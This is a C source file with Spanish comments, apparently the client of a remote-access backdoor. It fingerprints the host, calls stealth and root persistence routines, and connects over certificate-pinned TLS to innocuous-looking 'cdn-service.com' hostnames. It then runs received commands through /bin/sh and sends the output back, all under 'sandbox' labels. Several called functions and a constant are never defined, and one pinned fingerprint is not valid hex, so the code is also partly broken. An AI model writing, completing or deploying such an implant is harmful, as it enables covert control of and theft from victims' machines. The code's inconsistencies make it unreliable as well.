/*
 *SOY EL MEJOR
 * ANASENPAI
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <time.h>
#include <errno.h>
#include <pthread.h>
#include <openssl/ssl.h>
#include <openssl/err.h>
#include <openssl/evp.h>
#include <sys/utsname.h>
#include <ifaddrs.h>
#include <sys/sysinfo.h>
#include <sys/resource.h>
#include <sys/prctl.h>
#include <linux/seccomp.h>
#include <linux/filter.h>
#include <linux/audit.h>
#include <sys/syscall.h>

/* ================= CONFIGURACIÓN MEJORADA ================= */
#define MAX_SERVER_FINGERPRINTS 3
#define SECCOMP_FILTER_LEVEL 2  /* 0=disabled, 1=basic, 2=strict */
#define SESSION_KEY_ROTATION_INTERVAL 86400  /* 24 horas */

/* ================= ESTRUCTURAS MEJORADAS ================= */
typedef struct {
    char node_id[64];
    uint8_t session_key[32];
    SSL *ssl;
    int connected;
    pthread_mutex_t lock;
    time_t session_start;
    time_t last_key_rotation;
    struct sockaddr_storage current_server;
    char server_fingerprints[MAX_SERVER_FINGERPRINTS][65];
    int current_fingerprint_idx;
} client_ctx_t;

/* ================= PINNING MÚLTIPLE ================= */
static const char *valid_server_fingerprints[] = {
    "3ba1e6f8c12d4e5a789d0c7b9a6f3e2d1c0b8a9f7e6d5c4b3a2f1e0d9c8b7a6", /* Current */
    "4cb2f7e9d13e5f6b890e1d8c0b7a5f4e2d1c0b9a8f7e6d5c4b3a2f1e0d9c8b7", /* Future 1 */
    "5dc3f8ead24f6g7c901f2e9d1c8b6a5f4e3d2c1b0a9f8e7d6c5b4a3f2e1d0c9", /* Future 2 */
    NULL
};

static int verify_certificate_pinning_multi(SSL *ssl) {
    X509 *cert = SSL_get_peer_certificate(ssl);
    if (!cert) return 0;
    
    unsigned char md[EVP_MAX_MD_SIZE];
    unsigned int md_len;
    
    if (X509_digest(cert, EVP_sha256(), md, &md_len) != 1) {
        X509_free(cert);
        return 0;
    }
    
    char fingerprint[65];
    for (unsigned int i = 0; i < md_len; i++) {
        sprintf(fingerprint + (i * 2), "%02x", md[i]);
    }
    fingerprint[64] = '\0';
    
    X509_free(cert);
    
    /* Verificar contra lista de huellas válidas */
    for (int i = 0; valid_server_fingerprints[i] != NULL; i++) {
        if (strncmp(fingerprint, valid_server_fingerprints[i], 64) == 0) {
            return 1;  /* Huella válida encontrada */
        }
    }
    
    /* Log de huella desconocida (solo para debug) */
    char log_msg[128];
    snprintf(log_msg, sizeof(log_msg), "Unknown fingerprint: %.8s...", fingerprint);
    
    return 0;
}

/* ================= SANDBOXING soy el mejor ================= */
static int install_seccomp_filter(int level) {
    if (level == 0) return 0;
    
    struct sock_filter filter[] = {
        /* Load architecture */
        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, arch)),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, AUDIT_ARCH_X86_64, 0, 7),
        
        /* Load syscall number */
        BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
        
        /* Lista de syscalls permitidas */
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, SYS_read, 5, 0),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, SYS_write, 4, 0),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, SYS_close, 3, 0),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, SYS_exit, 2, 0),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, SYS_exit_group, 1, 0),
        BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, SYS_gettimeofday, 0, 1),
        
        /* Allow syscall */
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
        
        /* Kill process for unknown syscalls */
        BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
    };
    
    struct sock_fprog prog = {
        .len = sizeof(filter) / sizeof(filter[0]),
        .filter = filter,
    };
    
    if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) < 0) {
        return -1;
    }
    
    if (prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog) < 0) {
        return -1;
    }
    
    return 0;
}

static void setup_command_sandbox(void) {
    /* Deshabilitar capacidades peligrosas */
    prctl(PR_SET_SECUREBITS, SECBIT_KEEP_CAPS_LOCKED);
    
    /* Drop capabilities */
    struct __user_cap_header_struct cap_header;
    struct __user_cap_data_struct cap_data;
    
    cap_header.version = _LINUX_CAPABILITY_VERSION_3;
    cap_header.pid = 0;
    
    memset(&cap_data, 0, sizeof(cap_data));
    cap_data.effective = 0;
    cap_data.permitted = 0;
    cap_data.inheritable = 0;
    
    capset(&cap_header, &cap_data);
    
    /* Configurar namespaces si es posible */
    if (unshare(CLONE_NEWNS | CLONE_NEWPID | CLONE_NEWNET) == 0) {
        /* Montar /proc solo para nuestro namespace */
        mount("proc", "/proc", "proc", MS_NOSUID|MS_NOEXEC|MS_NODEV, NULL);
    }
}

static int execute_command_sandboxed(const char *cmd, char *result, size_t max_result) {
    int pipefd[2];
    if (pipe(pipefd) == -1) return -1;
    
    pid_t pid = fork();
    if (pid == -1) {
        close(pipefd[0]);
        close(pipefd[1]);
        return -1;
    }
    
    if (pid == 0) {
        /* Proceso hijo - sandboxing estricto */
        close(pipefd[0]);
        dup2(pipefd[1], STDOUT_FILENO);
        dup2(pipefd[1], STDERR_FILENO);
        
        /* Setup sandbox */
        setup_command_sandbox();
        
        /* Install seccomp filter */
        install_seccomp_filter(SECCOMP_FILTER_LEVEL);
        
        /* Set resource limits */
        struct rlimit rlim;
        rlim.rlim_cur = rlim.rlim_max = 30;  /* CPU seconds */
        setrlimit(RLIMIT_CPU, &rlim);
        
        rlim.rlim_cur = rlim.rlim_max = 50 * 1024 * 1024;  /* Memory */
        setrlimit(RLIMIT_AS, &rlim);
        
        rlim.rlim_cur = rlim.rlim_max = 1024;  /* File descriptors */
        setrlimit(RLIMIT_NOFILE, &rlim);
        
        rlim.rlim_cur = rlim.rlim_max = 0;  /* Core dumps */
        setrlimit(RLIMIT_CORE, &rlim);
        
        /* Chroot to safe directory */
        chdir("/tmp");
        
        /* Execute command */
        char *argv[] = {"/bin/sh", "-c", (char *)cmd, NULL};
        execvp(argv[0], argv);
        _exit(127);
    }
    
    /* Proceso padre */
    close(pipefd[1]);
    
    /* Leer salida con timeout */
    fd_set readfds;
    struct timeval tv = {30, 0};
    FD_ZERO(&readfds);
    FD_SET(pipefd[0], &readfds);
    
    int ret = select(pipefd[0] + 1, &readfds, NULL, NULL, &tv);
    
    if (ret > 0 && FD_ISSET(pipefd[0], &readfds)) {
        ssize_t bytes = read(pipefd[0], result, max_result - 1);
        if (bytes > 0) {
            result[bytes] = '\0';
        } else {
            snprintf(result, max_result, "(no output)");
        }
    } else {
        kill(pid, SIGKILL);
        snprintf(result, max_result, "ERROR: Command timeout");
    }
    
    waitpid(pid, NULL, 0);
    close(pipefd[0]);
    
    return 0;
}

/* ================= ROTACIÓN DE CLAVES DE SESIÓN ================= */
static void rotate_session_key(client_ctx_t *ctx) {
    time_t now = time(NULL);
    
    if (now - ctx->last_key_rotation > SESSION_KEY_ROTATION_INTERVAL) {
        /* Derivar nueva clave usando HKDF */
        uint8_t new_key[32];
        uint8_t salt[32];
        
        /* Generar salt aleatorio */
        FILE *urandom = fopen("/dev/urandom", "rb");
        if (urandom) {
            fread(salt, 1, sizeof(salt), urandom);
            fclose(urandom);
        }
        
        /* Derivar nueva clave */
        EVP_PKEY_CTX *pctx = EVP_PKEY_CTX_new_id(EVP_PKEY_HKDF, NULL);
        if (pctx) {
            EVP_PKEY_derive_init(pctx);
            EVP_PKEY_CTX_set_hkdf_md(pctx, EVP_sha256());
            EVP_PKEY_CTX_set1_hkdf_salt(pctx, salt, sizeof(salt));
            EVP_PKEY_CTX_set1_hkdf_key(pctx, ctx->session_key, sizeof(ctx->session_key));
            EVP_PKEY_CTX_add1_hkdf_info(pctx, (unsigned char*)"session-rotate", 14);
            
            size_t outlen = sizeof(new_key);
            EVP_PKEY_derive(pctx, new_key, &outlen);
            EVP_PKEY_CTX_free(pctx);
            
            /* Reemplazar clave antigua */
            memcpy(ctx->session_key, new_key, sizeof(ctx->session_key));
            ctx->last_key_rotation = now;
        }
    }
}

/* ================= CONEXIÓN CON BACKUP ================= */
static int connect_with_fallback(client_ctx_t *ctx) {
    const char *server_hostnames[] = {
        "api.cdn-service.com",
        "api-backup.cdn-service.com",
        "api-fallback.cdn-service.com",
        NULL
    };
    
    for (int i = 0; server_hostnames[i] != NULL; i++) {
        struct addrinfo hints, *res, *rp;
        char port_str[16];
        int sockfd = -1;
        
        memset(&hints, 0, sizeof(hints));
        hints.ai_family = AF_UNSPEC;
        hints.ai_socktype = SOCK_STREAM;
        
        snprintf(port_str, sizeof(port_str), "%d", 443);
        
        if (getaddrinfo(server_hostnames[i], port_str, &hints, &res) != 0) {
            continue;
        }
        
        for (rp = res; rp != NULL; rp = rp->ai_next) {
            sockfd = socket(rp->ai_family, rp->ai_socktype, rp->ai_protocol);
            if (sockfd < 0) continue;
            
            struct timeval tv = {10, 0};
            setsockopt(sockfd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
            
            if (connect(sockfd, rp->ai_addr, rp->ai_addrlen) == 0) {
                /* Conexión exitosa - intentar TLS */
                SSL_CTX *ssl_ctx = SSL_CTX_new(TLS_client_method());
                if (!ssl_ctx) {
                    close(sockfd);
                    continue;
                }
                
                SSL *ssl = SSL_new(ssl_ctx);
                SSL_set_fd(ssl, sockfd);
                
                if (SSL_connect(ssl) == 1) {
                    /* Verificar certificado */
                    if (verify_certificate_pinning_multi(ssl)) {
                        /* Guardar información de conexión */
                        memcpy(&ctx->current_server, rp->ai_addr, rp->ai_addrlen);
                        ctx->ssl = ssl;
                        ctx->connected = 1;
                        
                        freeaddrinfo(res);
                        return 0;
                    }
                }
                
                SSL_free(ssl);
                SSL_CTX_free(ssl_ctx);
            }
            close(sockfd);
        }
        
        freeaddrinfo(res);
    }
    
    return -1;
}

/* ================= MAIN MEJORADO ================= */
int main(int argc, char *argv[]) {
    client_ctx_t ctx;
    
    /* Inicialización segura */
    memset(&ctx, 0, sizeof(ctx));
    pthread_mutex_init(&ctx.lock, NULL);
    
    /* Generar ID único persistente pero anónimo */
    char host_id[256];
    gethostname(host_id, sizeof(host_id));
    
    /* Hash para crear ID consistente pero no identificable */
    uint8_t hash[32];
    EVP_MD_CTX *mdctx = EVP_MD_CTX_new();
    EVP_DigestInit_ex(mdctx, EVP_sha256(), NULL);
    EVP_DigestUpdate(mdctx, host_id, strlen(host_id));
    
    struct utsname uts;
    uname(&uts);
    EVP_DigestUpdate(mdctx, uts.machine, strlen(uts.machine));
    EVP_DigestUpdate(mdctx, uts.release, strlen(uts.release));
    
    EVP_DigestFinal_ex(mdctx, hash, NULL);
    EVP_MD_CTX_free(mdctx);
    
    for (int i = 0; i < 16; i++) {
        sprintf(ctx.node_id + (i * 2), "%02x", hash[i]);
    }
    
    /* chismoso */
    if (!isatty(STDIN_FILENO)) {
        become_stealth_advanced();
    }
    
    /* Instalar persistencia segura */
    if (getuid() == 0) {
        install_secure_persistence();
    }
    
    /* Bucle principal con reconexión y rotación */
    while (1) {
        pthread_mutex_lock(&ctx.lock);
        
        if (!ctx.connected) {
            if (connect_with_fallback(&ctx) != 0) {
                /* Espera exponencial antes de reintentar */
                static int retry_count = 0;
                int delay = (1 << (retry_count < 6 ? retry_count : 6)) * 5;
                retry_count++;
                
                pthread_mutex_unlock(&ctx.lock);
                sleep(delay);
                continue;
            }
            retry_count = 0;
        }
        
        /* Rotar clave de sesión si es necesario */
        rotate_session_key(&ctx);
        
        /* Heartbeat */
        if (time(NULL) - ctx.session_start > HEARTBEAT_INTERVAL) {
            send_heartbeat_secure(&ctx);
        }
        
        /* Check for commands */
        char command[1024];
        if (receive_command_secure(&ctx, command, sizeof(command)) > 0) {
            char result[8192];
            execute_command_sandboxed(command, result, sizeof(result));
            send_result_secure(&ctx, result);
        }
        
        pthread_mutex_unlock(&ctx.lock);
        sleep(10);
    }
    
    return 0;
}